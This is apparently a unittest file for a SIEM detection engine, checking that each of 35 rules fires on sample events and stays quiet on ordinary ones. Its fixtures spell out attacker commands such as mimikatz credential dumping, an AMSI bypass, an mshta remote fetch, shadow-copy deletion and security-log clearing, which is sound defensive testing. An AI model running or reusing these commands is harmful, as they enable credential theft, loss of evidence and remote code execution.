"""Every built-in rule: fires on what the collectors produce, stays quiet on
near misses, and is not silenced by a trivial change to the command."""
import unittest
from unittest.mock import patch

import collector
import rules
import database as db
from detect_support import (DetectionTestCase, forwarded, local_event, local_sysmon, process, syslog)


def failed_logon(user, ip="203.0.113.9"):
    return forwarded("Security", 4625, TargetUserName=user, SubjectUserName="-", IpAddress=ip)


class EveryRuleCanFire(DetectionTestCase):
    """One realistic event sequence per registered rule."""

    SEQUENCES = {
        "rule_brute_force": [failed_logon("bob")] * 5,
        "rule_password_spray": [failed_logon(u) for u in ("a", "b", "c", "d")],
        "rule_account_lockout": [forwarded("Security", 4740, TargetUserName="bob")],
        "rule_new_admin_account": [forwarded("Security", 4732, TargetUserName="Administrators",
                                             SubjectUserName="helpdesk", MemberName="CN=bob,DC=lab")],
        "rule_log_cleared": [forwarded("Security", 1102)],
        "rule_suspicious_process": [process("mimikatz.exe sekurlsa::logonpasswords")],
        "rule_suspicious_powershell": [process("powershell.exe -enc SQBFAFgA")],
        "rule_siem_login_brute_force": [dict(source="SIEM", event_id=9001, event_type="SIEM_FailedLogin",
                                             user="admin", source_ip="203.0.113.9", host="mini-siem",
                                             message="Failed login")] * 5,
        "rule_discovery_burst": [process(c) for c in ("whoami", "systeminfo", "tasklist", "net.exe user")],
        "rule_lolbin_abuse": [process("mshta.exe http://198.51.100.7/a.hta")],
        "rule_registry_persistence": [process(
            r'REG ADD "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V Test /D calc.exe')],
        "rule_indicator_removal": [process("wevtutil cl Security")],
        "rule_remote_service_execution": [process(r"net use \\srv01\ADMIN$ /user:bob")],
        "rule_shadow_copy_deletion": [process("vssadmin.exe delete shadows /all /quiet")],
        "rule_unsecured_credential_search": [process("cmdkey /list")],
        "rule_masquerading": [process("svchost.exe -k netsvcs", image=r"C:\Users\Public\svchost.exe",
                                      parent=r"C:\Windows\System32\cmd.exe")],
        "rule_suspicious_parent_child": [process("cmd.exe /c calc",
                                                 parent=r"C:\Program Files\Microsoft Office\WINWORD.EXE")],
        "rule_powershell_downgrade": [process("powershell.exe -version 2 -c Get-Host")],
        "rule_powershell_obfuscation": [process("powershell -c I`E`X ([char]73+[char]69+'a'+'b'+'c'+'d')")],
        "rule_amsi_bypass": [process("powershell -c [Ref].Assembly.GetType('x.AmsiUtils')")],
        "rule_lsass_access_suspicious": [forwarded("Sysmon", 10, SourceImage=r"C:\tmp\pd.exe",
                                                   TargetImage=r"C:\Windows\System32\lsass.exe",
                                                   GrantedAccess="0x1FFFFF")],
        "rule_process_injection": [forwarded("Sysmon", 8, SourceImage=r"C:\tmp\a.exe",
                                             TargetImage=r"C:\Windows\explorer.exe")],
        "rule_dns_tunneling": [forwarded("Sysmon", 22, Image=r"C:\tmp\a.exe",
                                         QueryName="a" * 50 + ".t.example.com")],
        "rule_kerberoasting": [forwarded("Security", 4769, TargetUserName="bob@LAB.LOCAL", ServiceName="svc",
                                         TicketEncryptionType="0x17", TicketOptions="0x40810000")] * 3,
        "rule_usb_device": [forwarded("Security", 6416, SubjectUserName="bob")],
        "rule_scheduled_task_created": [forwarded("Security", 4698, SubjectUserName="bob", TaskName="x")],
        "rule_service_installed": [forwarded("System", 7045, ServiceName="x", ImagePath="C:\\x.exe")],
        "rule_ssh_brute_force": [syslog("sshd", "Failed password for root from 203.0.113.9 port 22 ssh2")] * 5,
        "rule_linux_privilege_escalation": [syslog("su", "(to root) bob on pts/0")],
        "rule_suspicious_sudo_command": [syslog(
            "sudo", "bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/curl http://x")],
        "rule_linux_user_created": [syslog("useradd", "new user: name=eve, UID=1002, GID=1002")],
        "rule_linux_user_added_to_privileged_group": [syslog("usermod", "add 'eve' to group 'sudo'")],
    }

    def test_catalog_is_covered_and_still_35_rules(self):
        special = {"rule_ioc_match", "rule_unusual_login_hour", "rule_new_source_ip"}
        self.assertEqual(set(self.SEQUENCES) | special, set(rules.RULE_CATALOG))
        self.assertEqual(len(rules.RULE_CATALOG), 35)
        self.assertEqual({r.__name__ for r in rules.RULES} - set(rules.RULE_CATALOG) , {rules.RULES[-1].__name__})

    def test_each_rule_fires_through_the_real_parsers(self):
        for key, events in self.SEQUENCES.items():
            with self.subTest(rule=key):
                self.setUp()
                rules.register_all_rules()
                self.feed(*events)
                hits = {r["rule_key"]: r["hit_count"] for r in db.list_rule_registry()}
                self.assertGreaterEqual(hits[key], 1)

    def test_ioc_and_anomaly_rules_fire(self):
        db.add_ioc("bad.example", "domain", "", "t")
        self.assertFires("IOC Watchlist", process("curl http://bad.example/x"))
        logon = dict(source="Security", event_id=4624, event_type="SuccessfulLogon", user="amy",
                     source_ip="10.0.0.2", host="w", message="")
        self.feed(*[{**logon, "timestamp": f"2026-01-0{d}T09:00:00"} for d in range(1, 9)])
        names = self.names({**logon, "source_ip": "198.51.100.7", "timestamp": "2026-01-10T03:00:00"})
        self.assertIn("Anomaly - Unusual Login Hour", names)
        self.assertIn("Anomaly - Login From New Source IP", names)

    def test_ordinary_activity_raises_nothing(self):
        for event in (process("notepad.exe C:\\notes.txt", image=r"C:\Windows\System32\notepad.exe"),
                      process("svchost.exe -k netsvcs", image=r"C:\Windows\System32\svchost.exe",
                              parent=r"C:\Windows\System32\services.exe"),
                      forwarded("Security", 4624, TargetUserName="bob", IpAddress="10.0.0.5"),
                      forwarded("Sysmon", 22, Image=r"C:\a.exe", QueryName="www.example.com"),
                      syslog("sudo", "bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt update"),
                      syslog("sshd", "Accepted publickey for bob from 10.0.0.5 port 22 ssh2: RSA SHA256:x")):
            with self.subTest(message=event["message"]):
                self.assertEqual(self.names(event), [])


class Watchlist(DetectionTestCase):
    def test_case_does_not_hide_an_indicator(self):
        db.add_ioc("Evil.example", "domain", "", "t")
        self.assertFires("IOC Watchlist", forwarded("Sysmon", 22, Image="a.exe", QueryName="c2.eViL.EXAMPLE"))

    def test_ip_matches_whole_addresses_only(self):
        db.add_ioc("198.51.100.7", "ip", "", "t")
        self.assertSilent("IOC Watchlist", process("ping 198.51.100.70"))
        self.assertSilent("IOC Watchlist", process("ping 1198.51.100.7"))
        self.assertFires("IOC Watchlist", process("ping 198.51.100.7"))
        self.assertFires("IOC Watchlist", failed_logon("bob", "::ffff:198.51.100.7"))


class NewSourceAddress(DetectionTestCase):
    def test_first_remote_logon_of_a_local_only_account(self):
        logon = dict(source="Security", event_id=4624, event_type="SuccessfulLogon", user="amy",
                     source_ip="", host="w", message="")
        self.assertSilent("New Source IP", *[logon] * 8)
        self.assertFires("New Source IP", {**logon, "source_ip": "198.51.100.7"})


class OneBrokenStepDoesNotSilenceTheRest(DetectionTestCase):
    def test_other_rules_still_run(self):
        def broken(_log):
            raise RuntimeError("boom")
        with patch.object(rules, "RULES", [broken] + rules.RULES):
            self.assertFires("Audit Log Cleared", forwarded("Security", 1102))

    def test_failing_follow_up_steps_do_not_stop_the_other_alerts(self):
        with patch.object(rules.soar, "check_playbooks", side_effect=RuntimeError("boom")):
            names = self.names(process("vssadmin delete shadows"))
        self.assertIn("Shadow Copy / Backup Deletion", names)
        self.assertIn("Suspicious Process Execution", names)

    def test_a_non_text_message_is_still_evaluated(self):
        self.assertFires("Audit Log Cleared", {**forwarded("Security", 1102), "message": 5, "user": None})


if __name__ == "__main__":
    unittest.main()
